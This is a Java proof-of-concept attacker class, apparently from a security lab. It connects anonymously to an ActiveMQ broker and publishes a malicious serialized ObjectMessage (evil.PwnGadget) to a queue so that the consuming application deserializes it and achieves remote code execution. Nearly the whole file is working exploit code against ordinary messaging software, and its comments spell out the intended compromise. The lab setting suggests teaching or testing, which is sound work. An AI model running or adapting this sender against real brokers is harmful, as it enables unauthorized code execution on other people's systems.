package lab.attacker;

import org.apache.activemq.ActiveMQConnectionFactory;

import javax.jms.Connection;
import javax.jms.Destination;
import javax.jms.MessageProducer;
import javax.jms.ObjectMessage;
import javax.jms.Session;

import evil.PwnGadget;

/**
 * The "attacker with network access to the broker".
 *
 * Connects anonymously (no credentials — mirroring a consumer that calls
 * createConnection() with no user/pass, which implies the broker accepts
 * unauthenticated producers) and publishes a single malicious ObjectMessage
 * to the same queue the object-message listener consumes (AppQueue).
 *
 * The consumer will call getObject() on it and deserialize -> RCE.
 */
public class Attacker {
    public static void main(String[] args) throws Exception {
        String brokerUrl = System.getenv().getOrDefault("BROKER_URL", "tcp://localhost:61616");
        String queue     = System.getenv().getOrDefault("QUEUE", "AppQueue");
        String marker    = args.length > 0 ? args[0] : "deser-poc";

        ActiveMQConnectionFactory factory = new ActiveMQConnectionFactory(brokerUrl);
        factory.setTrustAllPackages(true); // producer side only serializes; needed to send arbitrary class

        Connection connection = factory.createConnection();
        connection.start();
        Session session = connection.createSession(false, Session.AUTO_ACKNOWLEDGE);
        Destination destination = session.createQueue(queue);
        MessageProducer producer = session.createProducer(destination);

        ObjectMessage message = session.createObjectMessage(new PwnGadget(marker));

        System.out.println("[attacker] connected anonymously to " + brokerUrl);
        System.out.println("[attacker] publishing malicious ObjectMessage (evil.PwnGadget) to queue '" + queue + "'");
        producer.send(message);
        System.out.println("[attacker] payload sent. The consumer's getObject() will now deserialize it.");

        session.close();
        connection.close();
    }
}
